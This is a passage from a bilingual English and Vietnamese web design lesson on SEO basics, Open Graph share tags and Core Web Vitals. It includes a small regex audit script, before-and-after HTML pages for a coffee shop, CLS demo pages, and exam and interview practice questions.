&lt;body&gt;
  &lt;h1&gt;Quán cà phê Gác Nhỏ&lt;/h1&gt;
  &lt;h1&gt;Thực đơn&lt;/h1&gt;
  &lt;h4&gt;Cà phê muối&lt;/h4&gt;
  &lt;img src="01-hero.svg"&gt;
  &lt;p&gt;Muốn xem thực đơn đầy đủ? &lt;a href=&quot;menu.html"&gt;Bấm vào đây&lt;/a&gt;&lt;/p&gt;
  &lt;img src="01-hero.svg" alt=""&gt;
&lt;/body&gt;
&lt;/html&gt;</code></pre>
<pre><code class="language-html">&lt;svg xmlns="http://www.w3.org/2000/svg" width="1200" height="630" viewBox="0 0 1200 630"&gt;&lt;rect width="1200" height="630" fill="#c8a27a"/&gt;&lt;circle cx="600" cy="315" r="170" fill="#5b3a29"/&gt;&lt;circle cx="600" cy="315" r="120" fill="#e9d5bd"/&gt;&lt;/svg&gt;</code></pre>
<p>Step 2: the audit script. Run it with the two pages as arguments: <code>node 03-audit.mjs 01-trang-xau.html 02-trang-tot.html</code>.</p>
<pre><code class="language-javascript">// Basic SEO check with regex (enough for learning; real tools use an HTML parser).
import fs from 'node:fs';

function audit(html) {
  const r = [];
  const ok = (pass, name, detail) =&gt; r.push({ pass, name, detail: detail || '' });
  const title = (html.match(/&lt;title&gt;([&#92;s&#92;S]*?)&lt;&#92;/title&gt;/i) || [])[1];
  ok(!!title, 'có &lt;title&gt;', title ? '"' + title.trim() + '" (' + title.trim().length + ' ký tự)' : 'thiếu');
  ok(/&lt;html[^&gt;]*&#92;blang="/i.test(html), '&lt;html lang&gt;');
  ok(/&lt;meta[^&gt;]*name="viewport"/i.test(html), 'meta viewport');
  ok(/&lt;meta[^&gt;]*name="description"[^&gt;]*content="[^"]+"/i.test(html), 'meta description');
  ok(/&lt;link[^&gt;]*rel="canonical"/i.test(html), 'link canonical');
  const levels = [...html.matchAll(/&lt;h([1-6])[&#92;s&gt;]/gi)].map((m) =&gt; Number(m[1]));
  const h1 = levels.filter((n) =&gt; n === 1).length;
  ok(h1 === 1, 'đúng 1 thẻ h1', 'có ' + h1);
  const skipped = levels.some((n, i) =&gt; i &gt; 0 &amp;&amp; n - levels[i - 1] &gt; 1);
  ok(!skipped, 'heading không nhảy cấp', 'thứ tự: h' + levels.join(' → h'));
  const imgs = html.match(/&lt;img&#92;b[^&gt;]*&gt;/gi) || [];
  const noAlt = imgs.filter((t) =&gt; !/&#92;balt=/i.test(t)).length;
  const emptyAlt = imgs.filter((t) =&gt; /&#92;balt=""/i.test(t)).length;
  ok(noAlt === 0, 'mọi &lt;img&gt; có thuộc tính alt', noAlt + '/' + imgs.length + ' ảnh không có alt');
  ok(emptyAlt === 0, 'không có alt rỗng', emptyAlt + ' ảnh alt="" (chỉ đúng nếu ảnh trang trí)');
  const noSize = imgs.filter((t) =&gt; !(/&#92;bwidth=/i.test(t) &amp;&amp; /&#92;bheight=/i.test(t))).length;
  ok(noSize === 0, 'mọi &lt;img&gt; có width + height', noSize + '/' + imgs.length + ' ảnh thiếu');
  const texts = [...html.matchAll(/&lt;a&#92;b[^&gt;]*&gt;([&#92;s&#92;S]*?)&lt;&#92;/a&gt;/gi)].map((m) =&gt; m[1].trim().toLowerCase());
  const bad = texts.filter((t) =&gt; ['bấm vào đây', 'click here', 'xem thêm', 'tại đây'].includes(t));
  ok(bad.length === 0, 'chữ liên kết có nghĩa', bad.length ? 'chữ xấu: "' + bad.join('", "') + '"' : '');
  const missingOg = ['og:title', 'og:type', 'og:image', 'og:url'].filter((p) =&gt; !html.includes('property="' + p + '"'));
  ok(missingOg.length === 0, 'Open Graph đủ 4 thẻ bắt buộc', missingOg.length ? 'thiếu: ' + missingOg.join(', ') : '');
  return r;
}

for (const file of process.argv.slice(2)) {
  const results = audit(fs.readFileSync(file, 'utf8'));
  console.log('== ' + file);
  for (const x of results) console.log((x.pass ? 'ĐẠT ' : 'LỖI ') + ' ' + x.name + (x.detail ? ' — ' + x.detail : ''));
  console.log('Tổng: ' + results.filter((x) =&gt; x.pass).length + '/' + results.length + ' đạt&#92;n');
}</code></pre>
<div class="out">== 01-trang-xau.html
ĐẠT  có &lt;title&gt; — "Trang chủ" (9 ký tự)
LỖI  &lt;html lang&gt;
LỖI  meta viewport
LỖI  meta description
LỖI  link canonical
LỖI  đúng 1 thẻ h1 — có 2
LỖI  heading không nhảy cấp — thứ tự: h1 → h1 → h4
LỖI  mọi &lt;img&gt; có thuộc tính alt — 1/2 ảnh không có alt
LỖI  không có alt rỗng — 1 ảnh alt="" (chỉ đúng nếu ảnh trang trí)
LỖI  mọi &lt;img&gt; có width + height — 2/2 ảnh thiếu
LỖI  chữ liên kết có nghĩa — chữ xấu: "bấm vào đây"
LỖI  Open Graph đủ 4 thẻ bắt buộc — thiếu: og:title, og:type, og:image, og:url
Tổng: 1/12 đạt

== 02-trang-tot.html
ĐẠT  có &lt;title&gt; — "Cà phê muối Gác Nhỏ — quán cà phê ở Thủ Đức" (43 ký tự)
ĐẠT  &lt;html lang&gt;
ĐẠT  meta viewport
ĐẠT  meta description
ĐẠT  link canonical
ĐẠT  đúng 1 thẻ h1 — có 1
ĐẠT  heading không nhảy cấp — thứ tự: h1 → h2 → h3
ĐẠT  mọi &lt;img&gt; có thuộc tính alt — 0/1 ảnh không có alt
ĐẠT  không có alt rỗng — 0 ảnh alt="" (chỉ đúng nếu ảnh trang trí)
ĐẠT  mọi &lt;img&gt; có width + height — 0/1 ảnh thiếu
ĐẠT  chữ liên kết có nghĩa
ĐẠT  Open Graph đủ 4 thẻ bắt buộc
Tổng: 12/12 đạt</div>
<p>Step 3: the fixed page. Compare it with the bad one: <code>lang</code>, viewport, a descriptive title and description, canonical, the four Open Graph tags, one h1 and ordered headings, <code>alt</code> and size on the image, and meaningful link text.</p>
<pre><code class="language-html">&lt;!DOCTYPE html&gt;
&lt;html lang="vi"&gt;
&lt;head&gt;
  &lt;meta charset="utf-8"&gt;
  &lt;meta name="viewport" content="width=device-width, initial-scale=1"&gt;
  &lt;title&gt;Cà phê muối Gác Nhỏ — quán cà phê ở Thủ Đức&lt;/title&gt;
  &lt;meta name="description" content="Gác Nhỏ bán cà phê muối, bạc xỉu và bánh nướng gần Đại học FPT TP.HCM. Mở cửa 7h–22h, có chỗ ngồi học nhóm."&gt;
  &lt;link rel="canonical" href=&quot;https://example.com/thuc-don/ca-phe-muoi"&gt;
  &lt;meta property="og:type" content="website"&gt;
  &lt;meta property="og:title" content="Cà phê muối Gác Nhỏ"&gt;
  &lt;meta property="og:description" content="Quán cà phê gần Đại học FPT TP.HCM, có chỗ học nhóm."&gt;
  &lt;meta property="og:image" content="https://example.com/anh/chia-se-1200x630.jpg"&gt;
  &lt;meta property="og:url" content="https://example.com/thuc-don/ca-phe-muoi"&gt;
  &lt;meta property="og:locale" content="vi_VN"&gt;
&lt;/head&gt;
&lt;body&gt;
  &lt;h1&gt;Cà phê muối Gác Nhỏ&lt;/h1&gt;
  &lt;h2&gt;Thực đơn&lt;/h2&gt;
  &lt;h3&gt;Cà phê muối&lt;/h3&gt;
  &lt;img src="01-hero.svg" alt="Ly cà phê muối nhìn từ trên xuống" width="1200" height="630"&gt;
  &lt;p&gt;Muốn biết thêm? Xem &lt;a href=&quot;menu.html"&gt;thực đơn đầy đủ của Gác Nhỏ&lt;/a&gt;.&lt;/p&gt;
&lt;/body&gt;
&lt;/html&gt;</code></pre>
<p>Step 6: the two CLS pages. The bad page inserts a banner at the top and loads a picture with no reserved space; the good page keeps a slot of fixed height and gives the picture a box (<code>width</code>/<code>height</code> plus <code>aspect-ratio</code>). The <code>#slot</code> gets <code>min-height: 80px</code>, more than the real banner height (about 60 px: 18 × 2 padding plus one line of text with an emoji), so the banner never grows taller than the slot.</p>
<pre><code class="language-html">&lt;!DOCTYPE html&gt;
&lt;html lang="vi"&gt;
&lt;head&gt;
  &lt;meta charset="utf-8"&gt;
  &lt;meta name="viewport" content="width=device-width, initial-scale=1"&gt;
  &lt;title&gt;CLS xấu — nội dung nhảy khi banner hiện&lt;/title&gt;
  &lt;style&gt;
    body { font-family: system-ui, sans-serif; max-width: 640px; margin: 0 auto; padding: 16px; }
    .banner { background: #ffe08a; padding: 18px; border-radius: 8px; }
    img { max-width: 100%; }
  &lt;/style&gt;
&lt;/head&gt;
&lt;body&gt;
  &lt;div id="slot"&gt;&lt;/div&gt;
  &lt;h1&gt;Bài viết về cà phê muối&lt;/h1&gt;
  &lt;p&gt;Đoạn này bạn đang đọc dở…&lt;/p&gt;
  &lt;img id="hero" alt="Ly cà phê muối"&gt;
  &lt;p&gt;Đoạn cuối bài. Nếu bạn định bấm một liên kết ở đây, nó sắp bị đẩy đi.&lt;/p&gt;
  &lt;script&gt;
    // Simulates a slow banner/ad: inserted at the TOP of the page after 1.5 seconds
    setTimeout(() =&gt; {
      document.getElementById('slot').innerHTML = '&lt;div class="banner"&gt;🎉 Giảm 20% hôm nay!&lt;/div&gt;';
    }, 1500);
    // Simulates a slow image and does NOT declare its size
    setTimeout(() =&gt; { document.getElementById('hero').src = '01-hero.svg'; }, 2500);
  &lt;/script&gt;
&lt;/body&gt;
&lt;/html&gt;</code></pre>
<pre><code class="language-html">&lt;!DOCTYPE html&gt;
&lt;html lang="vi"&gt;
&lt;head&gt;
  &lt;meta charset="utf-8"&gt;
  &lt;meta name="viewport" content="width=device-width, initial-scale=1"&gt;
  &lt;title&gt;CLS tốt — chừa chỗ trước khi nội dung tới&lt;/title&gt;
  &lt;style&gt;
    body { font-family: system-ui, sans-serif; max-width: 640px; margin: 0 auto; padding: 16px; }
    #slot { min-height: 80px; }              /* space reserved for the banner in advance */
    .banner { background: #ffe08a; padding: 18px; border-radius: 8px; }
    img { display: block; width: 100%; height: auto; aspect-ratio: 1200 / 630; background: #eee; }  /* image box reserved in advance */
  &lt;/style&gt;
&lt;/head&gt;
&lt;body&gt;
  &lt;div id="slot"&gt;&lt;/div&gt;
  &lt;h1&gt;Bài viết về cà phê muối&lt;/h1&gt;
  &lt;p&gt;Đoạn này bạn đang đọc dở…&lt;/p&gt;
  &lt;img id="hero" alt="Ly cà phê muối" width="1200" height="630"&gt;
  &lt;p&gt;Đoạn cuối bài. Lần này liên kết ở đây đứng yên.&lt;/p&gt;
  &lt;script&gt;
    setTimeout(() =&gt; {
      document.getElementById('slot').innerHTML = '&lt;div class="banner"&gt;🎉 Giảm 20% hôm nay!&lt;/div&gt;';
    }, 1500);
    setTimeout(() =&gt; { document.getElementById('hero').src = '01-hero.svg'; }, 2500);
  &lt;/script&gt;
&lt;/body&gt;
&lt;/html&gt;</code></pre>
<div class="callout ok">The regex audit is a teaching tool: real tools (Lighthouse, validators) parse the HTML properly. But writing your own tiny checker is the fastest way to learn <em>what</em> is being checked.</div>

<h3>🎯 What the exam asks</h3>
<p>SEO is outside the official syllabus, so expect it rarely; what often appears are the foundations in this lesson (title, alt, headings, viewport). These are practice questions in the style of the TE; they are not copied from a real exam.</p>
<ol>
<li><strong>Which element sets the text shown on the browser tab and used as the headline of a search result?</strong> Answer: <code>&lt;title&gt;</code> inside <code>&lt;head&gt;</code>. The tempting wrong answer is <code>&lt;h1&gt;</code>: it is visible in the page, not on the tab.</li>
<li><strong>A purely decorative divider image is added. What is the right <code>alt</code>?</strong> Answer: <code>alt=""</code> (present but empty) so screen readers skip it. Wrong: leaving out the attribute (the reader may read the file name) or writing "divider image".</li>
<li><strong>The same article is reachable at <code>/ca-phe</code> and <code>/ca-phe?utm_source=fb</code>. How do you tell search engines the main URL?</strong> Answer: <code>&lt;link rel="canonical" href="…/ca-phe"&gt;</code>. Wrong: robots.txt (it only controls fetching, and would block both).</li>
<li><strong>A page is already in Google and must disappear. Which is correct?</strong> Answer: add <code>&lt;meta name="robots" content="noindex"&gt;</code> and leave the page crawlable so the bot sees it. Wrong: only <code>Disallow</code> in robots.txt, which does not remove an indexed URL and stops the bot from seeing the noindex.</li>
<li><strong>Lighthouse reports a high CLS caused by a hero image with no dimensions. Best fix?</strong> Answer: add <code>width</code> and <code>height</code> (or CSS <code>aspect-ratio</code>) so space is reserved. Wrong: <code>loading="lazy"</code> (does not reserve space and would hurt LCP).</li>
<li><strong>What happens on a phone if <code>&lt;meta name="viewport" content="width=device-width, initial-scale=1"&gt;</code> is missing?</strong> Answer: the phone lays the page out as a wide desktop screen (typically about 980 px) and then shrinks the whole page, so the text is tiny and users must zoom. Wrong: "the page does not display" (it still does) or "the page becomes responsive on its own" (the opposite: the desktop layout is just scaled down).</li>
<li><strong>What is <code>lang="vi"</code> on the <code>&lt;html&gt;</code> tag for?</strong> Answer: it declares the main language of the page so screen readers use the right pronunciation and the browser translates the page correctly (it will not offer to translate from the page's own language). Wrong: "it translates the content into that language" or "it switches to a font for that language": <code>lang</code> only declares, it neither translates nor changes fonts.</li>
</ol>
<p><strong>PE-style task (practice, not a promise of what appears):</strong> "Here is a page with an empty title, no <code>lang</code>, images without <code>alt</code>, headings jumping from h1 to h4. Fix it in 15 minutes." Work in this order, it covers most checklists: lang → title → viewport → headings → alt → link text → validate (<a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d6-1-on-te">exam review 6.1</a> has the general exam routine). You can also practise in the <a href="/exam?course=WED201c">exam room</a>.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — mixing up three "block" tools.</strong> robots.txt <code>Disallow</code> = "do not fetch". <code>noindex</code> = "do not show in search". Login/authorisation = "nobody may see". Only the third protects anything. Exams and interviews love this trio.</p></div>

<h3>How teams work in production</h3>
<ul>
<li><strong>The head is generated, not hand-written.</strong> A layout component builds title, description, canonical and og tags from each page's data (in Next.js, a metadata function on the server). Writers fill fields in a CMS; developers never paste tags by hand.</li>
<li><strong>Staging must not be indexed.</strong> Test sites get password protection (and <code>noindex</code> sent through the <code>X-Robots-Tag</code> HTTP header: a noindex directive delivered in the HTTP response, which also works for non-HTML files such as PDFs), because robots.txt alone does not protect them. The release checklist verifies production does <em>not</em> carry those.</li>
<li><strong>The sitemap is generated at build time</strong> from the same list of pages, so it never drifts; it is submitted once in Google Search Console, which then also reports indexing problems and a Core Web Vitals report.</li>
<li><strong>Performance has a budget</strong> (a performance budget is a limit set in advance, for example hero image under 200 KB or LCP under 2.5 s; going over turns the check red)<strong>.</strong> Lighthouse runs in CI on each pull request (a request to merge your code so teammates can review it) and fails if, say, the hero image is too big. Real-user numbers are collected with Google's small <code>web-vitals</code> JavaScript library and sent to a dashboard, because lab and field can disagree.</li>
<li><strong>Do not chase 100.</strong> Fix the biggest cause first (almost always: the hero image, third-party scripts, missing dimensions), re-measure, stop when real users are in the "good" range.</li>
</ul>
<div class="note-ct">On a real site like cuongthai.com, images are served as WebP from object storage, and pages come from Next.js. When you audit a site you own, start with "View page source" and the PageSpeed Insights field data: those two views cost nothing and answer most questions.</div>

<h3>What interviewers ask</h3>
<ul>
<li><strong>"What are the Core Web Vitals and how do you improve LCP?"</strong> Short answer: LCP = loading (the biggest element drawn, good ≤ 2.5 s), INP = responsiveness (good ≤ 200 ms), CLS = visual stability (good ≤ 0.1). For LCP I check the four parts: server time, when the hero starts downloading, file size, and render-blocking code. Typical fixes: compress and resize the image, WebP/AVIF, <code>fetchpriority="high"</code>, no lazy on the hero, defer scripts.</li>
<li><strong>"Does robots.txt protect /admin?"</strong> No. It is a public request to well-behaved bots, and it even advertises the path. Protect with authentication; use <code>noindex</code> to keep it out of search.</li>
<li><strong>"We built a React SPA and the Facebook link preview is empty. Why?"</strong> The share bot reads the first HTML, which in a client-rendered app is an empty shell. Fix: render the meta tags on the server (SSR/SSG, e.g. Next.js), then re-scrape in the Sharing Debugger. (The old workaround of serving bots a separate pre-rendered page is called dynamic rendering; Google no longer recommends it, so prefer SSR/SSG.)</li>
</ul>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok">
<ol>
<li>Create <code>seo-lab</code>. Save <code>01-trang-xau.html</code> and <code>03-audit.mjs</code>. Run <code>node 03-audit.mjs 01-trang-xau.html</code> and note which checks fail.</li>
<li>Copy the bad page to <code>my-fix.html</code> and fix it until the last audit line shows 12/12 checks passed. Do not look at <code>02-trang-tot.html</code> first.</li>
<li>Write a <code>robots.txt</code> for a site with a <code>/admin/</code> area and a <code>/tim-kiem</code> search page, and a <code>sitemap.xml</code> with 3 pages (use the script from section 6). Make sure the <code>&amp;</code> case is escaped.</li>
<li>Serve the folder and run Lighthouse (Mobile, Incognito) on <code>09-cls-xau.html</code> and <code>10-cls-tot.html</code>. Write down the CLS of each (if Lighthouse gives both pages about 0, use the Layout Shifts row from step 6 of the hands-on section).</li>
<li>Open "View page source" on the home page of cuongthai.com and on another site; search for <code>&lt;title&gt;</code> and <code>og:image</code>. Write which tags you found.</li>
</ol>
<p><strong>Done when:</strong> your fixed page passes all 12 checks in the audit, and the CLS you recorded for the "tot" page is about 0 (≤ 0.1) and lower than for the "xau" page (the good page should show no significant banner-or-picture shifts).</p>
</div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">SEO</span><span class="v">Search Engine Optimization: making a page easy for search engines to find and understand.</span></div>
<div class="kv"><span class="k">Open Graph (og:)</span><span class="v">Meta tags that describe the share card (title, image, description) for Facebook, Zalo and similar apps.</span></div>
<div class="kv"><span class="k">canonical</span><span class="v">A link telling search engines which URL is the main one among duplicates.</span></div>
<div class="kv"><span class="k">robots.txt / sitemap.xml</span><span class="v">A public file asking bots what not to fetch / a file listing the URLs you want found.</span></div>
<div class="kv"><span class="k">noindex</span><span class="v">A directive asking search engines not to show the page in results.</span></div>
<div class="kv"><span class="k">LCP / INP / CLS</span><span class="v">Loading, responsiveness and visual stability metrics of Core Web Vitals.</span></div>
<div class="kv"><span class="k">Lab data vs field data</span><span class="v">A simulated test run by you (Lighthouse) vs measurements from real visitors (CrUX).</span></div>
<div class="kv"><span class="k">Layout shift</span><span class="v">Visible content moving unexpectedly after it was drawn.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
<li>Every page needs a unique <code>&lt;title&gt;</code>, a human-written description, <code>lang</code>, the viewport tag, one h1 and ordered headings; descriptions help clicks, not ranking.</li>
<li>Use friendly, stable, accent-free URLs; remember the d-with-stroke letter does not decompose when you slugify.</li>
<li>Open Graph tags (title, type, image, url) with an absolute 1200×630-ish image control the Facebook/Zalo card; bots mostly read server HTML, and every value must be escaped.</li>
<li>robots.txt is a public request about fetching, sitemap.xml is a list of pages you want found; neither protects or guarantees anything; use noindex and login for those jobs.</li>
<li>LCP (≤ 2.5 s), INP (≤ 200 ms), CLS (≤ 0.1) are judged at the 75th percentile of real visits; Lighthouse is lab data, CrUX is field data.</li>
<li>Images and fonts cause most problems: right size/format, width and height, lazy only below the fold, fetchpriority on the hero, WOFF2 with swap and a Vietnamese subset.</li>
</ul>

<h3>📚 Full course material</h3>
<a class="link-card" href="https://developers.google.com/search/docs/fundamentals/seo-starter-guide" target="_blank" rel="noopener">
  <span class="lc-ico">🔎</span>
  <span class="lc-body"><span class="lc-title">Google Search Central — SEO Starter Guide</span><span class="lc-sub">Google's own plain-language guide to titles, snippets, URLs and links.</span></span>
</a>
<a class="link-card" href="https://web.dev/articles/vitals" target="_blank" rel="noopener">
  <span class="lc-ico">⚡</span>
  <span class="lc-body"><span class="lc-title">web.dev — Web Vitals</span><span class="lc-sub">The official definition and thresholds of LCP, INP and CLS.</span></span>
</a>
<a class="link-card" href="https://ogp.me/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">The Open Graph protocol</span><span class="lc-sub">The original specification of og: tags with examples.</span></span>
</a>
<a class="link-card" href="https://www.sitemaps.org/protocol.html" target="_blank" rel="noopener">
  <span class="lc-ico">🗺</span>
  <span class="lc-body"><span class="lc-title">sitemaps.org — Protocol</span><span class="lc-sub">Format, limits and escaping rules of sitemap.xml.</span></span>
</a>
<a class="link-card" href="https://developer.chrome.com/docs/lighthouse/overview" target="_blank" rel="noopener">
  <span class="lc-ico">🚦</span>
  <span class="lc-body"><span class="lc-title">Chrome for Developers — Lighthouse overview</span><span class="lc-sub">What Lighthouse measures and how to run it in DevTools or CI.</span></span>
</a>
<a class="link-card" href="https://datatracker.ietf.org/doc/html/rfc9309" target="_blank" rel="noopener">
  <span class="lc-ico">📑</span>
  <span class="lc-body"><span class="lc-title">RFC 9309 — Robots Exclusion Protocol</span><span class="lc-sub">The standard behind robots.txt: matching and longest-rule precedence.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">WED201c · Nâng cao · Bài A.4 · SEO và Core Web Vitals</span>
<h2>Trang mà không ai tìm thấy, không xem trước được hay tải chậm thì coi như không có người dùng: SEO cơ bản, thẻ chia sẻ và Core Web Vitals trong một bài</h2>
<p class="lead">Làm xong trang mới được một nửa việc. Nửa còn lại: <strong>công cụ tìm kiếm hiểu được trang</strong> (SEO = Search Engine Optimization, tối ưu cho công cụ tìm kiếm), <strong>link dán vào Facebook/Zalo hiện thẻ đẹp</strong> (Open Graph — giao thức thẻ chia sẻ) và <strong>trang tải nhanh, không giật nhảy</strong> (Core Web Vitals — bộ chỉ số trải nghiệm cốt lõi: LCP, INP, CLS). Học xong, bạn sửa được <code>&lt;head&gt;</code> của một trang bất kỳ, viết được <code>robots.txt</code> và <code>sitemap.xml</code>, đọc được báo cáo Lighthouse, và nói rõ vì sao một tấm ảnh hay một phông chữ làm trang chậm.</p>

<h3>Bài này nằm ở đâu trong môn (và vì sao đáng học)</h3>
<p>Bài này <strong>vượt giáo trình</strong>: đề TE/PE ít có khả năng hỏi <code>og:image</code> hay LCP; phần nền (title, alt, heading, viewport) mới hay gặp. Phần nền đó nằm ngay trong giáo trình: <code>&lt;title&gt;</code>, heading (thẻ tiêu đề h1–h6), <code>alt</code> (chữ mô tả ảnh) và chữ liên kết thuộc <strong>MOOC 1 – Module 3</strong> (trợ năng và xuất bản, <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d1-8-tro-nang-xuat-ban">bài 1.8</a>, và HTML ngữ nghĩa ở <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d1-6-dom-ngu-nghia">bài 1.6</a>); ảnh responsive thuộc <strong>MOOC 4 – Module 1–2, buổi 8</strong> (<a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d4-3-anh-chu-linh-hoat">bài 4.3</a>). Bài <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-2-trinh-duyet-ve">A.2</a> đã giải thích trình duyệt vẽ trang thế nào; ở đây ta <em>đo</em> kết quả bằng ba con số do Google công bố.</p>
<p>Ba tình huống thật:</p>
<ul>
<li><strong>Đồ án nhóm SWP391</strong> đưa lên mạng. Thầy dán link vào nhóm Zalo của lớp, thẻ xem trước hiện ô xám và chữ "Untitled". Nhìn cẩu thả, mà chỉ cần năm dòng trong <code>&lt;head&gt;</code> là xong.</li>
<li><strong>OJT ở công ty.</strong> Bên marketing nói "landing page (trang đích quảng cáo) mở chậm trên điện thoại, tiền chạy quảng cáo bị phí". Bạn được nhờ mở Lighthouse xem lỗi ở đâu. Hôm nay bạn học đúng việc đó.</li>
<li><strong>Web thật như cuongthai.com.</strong> Web này dùng Next.js, có thể đưa tiêu đề và thẻ chia sẻ vào HTML ngay từ máy chủ. Trong phần thực hành, bạn tự mở "View page source" (xem mã nguồn trang) trên một web thật để tìm thẻ đó.</li>
</ul>
<div class="callout ok">Đã học, không nhắc lại: trình duyệt dựng DOM và vẽ trang thế nào (<a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-2-trinh-duyet-ve">A.2</a>), thẻ meta <code>viewport</code> (<a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d4-2-media-query">4.2</a>), <code>srcset</code> (<a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d4-3-anh-chu-linh-hoat">4.3</a>). Khoá Courses đã có bài đo hiệu năng: <a href="/courses/web-foundations/learn?lessonSlug=wf-14-4-performance">web-foundations 14.4 — Đo hiệu năng</a>. Muốn học sâu cả nghề SEO và phân tích: khoá <a href="/courses/seo-analytics">SEO &amp; Analytics for the Web</a>.</div>

<h3>Bức tranh lớn: ba "người đọc" ghé trang của bạn, mỗi người cần một thứ</h3>
<p>Hình dung trang của bạn là một cửa hàng. Có ba loại khách bước vào, và không ai trong họ chỉ là "người cầm chuột".</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Bot tìm kiếm (crawler) — như thủ thư xếp sách vào kệ</div><div class="lz-nsub">Một chương trình (Googlebot) tải trang về, đọc <code>&lt;title&gt;</code>, heading, chữ, liên kết rồi quyết định trang nói về gì. Nếu không hiểu hoặc không vào được, không ai tìm thấy trang qua tìm kiếm. Công cụ: thẻ head, heading, <code>robots.txt</code>, <code>sitemap.xml</code>.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Bot xem trước link — như người trang trí tủ kính</div><div class="lz-nsub">Khi bạn dán link vào Facebook, Zalo hay Messenger, một bot tải trang về và dựng tấm thẻ nhỏ (ảnh, tiêu đề, tóm tắt). Nó đọc thẻ <strong>Open Graph</strong>. Công cụ: thẻ meta <code>og:</code>.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Người thật dùng điện thoại tầm trung — như khách bỏ đi nếu xếp hàng lâu</div><div class="lz-nsub">Họ muốn ảnh chính hiện nhanh, nút bấm có phản ứng, chữ không nhảy lung tung khi đang đọc. Ba cảm giác đó được đo bằng <strong>LCP, INP, CLS</strong>. Công cụ: tối ưu ảnh/phông, bớt JavaScript, chừa sẵn chỗ.</div></div></div>
</div>
<p>Một trang vào được Google qua các bước nào:</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Crawl (thu thập)</span><span class="lz-d">Bot tìm thấy một URL (từ liên kết hoặc từ sitemap), kiểm tra <code>robots.txt</code>, tải HTML về.</span></div>
<div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Render (dựng trang)</span><span class="lz-d">Nó dựng trang như trình duyệt (kể cả chạy JavaScript, bước này có thể phải xếp hàng nên chậm hơn).</span></div>
<div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Index (lập chỉ mục)</span><span class="lz-d">Lưu "trang nói về gì" vào một danh mục khổng lồ. Trang không có trong chỉ mục thì không bao giờ được hiện.</span></div>
<div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Rank (xếp hạng) và hiển thị</span><span class="lz-d">Mỗi lượt tìm, nó chọn trang tốt nhất, hiện tiêu đề và đoạn trích. Người tìm quyết định có bấm hay không.</span></div>
</div>
<p>Hai lời cảnh báo trung thực. Một: công thức xếp hạng chính xác không ai ngoài công ty tìm kiếm biết, nên hãy nghi ngờ ai "đảm bảo lên trang nhất". Hai: Google nói trải nghiệm trang (tốc độ, độ ổn định) chỉ là <em>một</em> trong nhiều tín hiệu; nội dung hữu ích đúng điều người ta tìm mới quan trọng hơn. Vì vậy ta làm tốt phần cơ bản rồi dừng, không ám ảnh.</p>

<h3>1. Thẻ &lt;head&gt;: tấm căn cước của trang</h3>
<p><code>&lt;head&gt;</code> (phần đầu tài liệu) không hiện trên trang nhưng là thứ bot và bot chia sẻ đọc đầu tiên. Một khuôn đáng dùng cho mọi trang:</p>
<pre><code class="language-html">&lt;!-- Khuôn &lt;head&gt; nên dùng cho mọi trang (đổi nội dung theo từng trang) --&gt;
&lt;!DOCTYPE html&gt;
&lt;html lang="vi"&gt;
&lt;head&gt;
  &lt;meta charset="utf-8"&gt;
  &lt;meta name="viewport" content="width=device-width, initial-scale=1"&gt;
  &lt;title&gt;Tên trang — Tên site&lt;/title&gt;
  &lt;meta name="description" content="1–2 câu mô tả đúng nội dung trang này."&gt;
  &lt;link rel="canonical" href=&quot;https://example.com/duong-dan-chinh-thuc"&gt;
  &lt;meta property="og:type" content="website"&gt;
  &lt;meta property="og:title" content="Tên trang"&gt;
  &lt;meta property="og:description" content="Mô tả ngắn khi chia sẻ."&gt;
  &lt;meta property="og:image" content="https://example.com/anh/chia-se-1200x630.jpg"&gt;
  &lt;meta property="og:url" content="https://example.com/duong-dan-chinh-thuc"&gt;
  &lt;meta name="twitter:card" content="summary_large_image"&gt;
&lt;/head&gt;
&lt;body&gt;&lt;/body&gt;
&lt;/html&gt;</code></pre>
<table>
<thead><tr><th>Thẻ</th><th>Ai đọc</th><th>Làm gì</th></tr></thead>
<tbody>
<tr><td><code>&lt;title&gt;</code></td><td>Tab trình duyệt, bookmark (dấu trang), kết quả tìm kiếm</td><td>Dòng tiêu đề của trang. Mỗi trang một tiêu đề riêng, mở đầu bằng thứ trang <em>là</em>, tên site đặt cuối. Google có thể tự viết lại nếu thấy tiêu đề khác hợp với câu tìm hơn.</td></tr>
<tr><td><code>meta name="description"</code></td><td>Kết quả tìm kiếm</td><td>Ứng viên cho đoạn chữ xám dưới tiêu đề. <strong>Không phải yếu tố xếp hạng</strong>; việc của nó là thuyết phục người thật bấm. Google có thể hiện chữ khác thay vì nó.</td></tr>
<tr><td><code>&lt;html lang="…"&gt;</code></td><td>Trình đọc màn hình, dịch trang, tìm kiếm</td><td>Khai báo ngôn ngữ để trình đọc màn hình đọc đúng giọng.</td></tr>
<tr><td><code>meta charset</code> / <code>viewport</code></td><td>Trình duyệt</td><td>Hiện đúng dấu (UTF-8) và đúng độ rộng trên điện thoại. Thiếu viewport thì cả bố cục lẫn kiểm tra di động của Google đều hỏng.</td></tr>
<tr><td><code>link rel="canonical"</code></td><td>Công cụ tìm kiếm</td><td>"Nếu nội dung này có nhiều URL (ví dụ có <code>?utm_source=</code>), URL NÀY là bản chính." Đây là gợi ý, không phải mệnh lệnh.</td></tr>
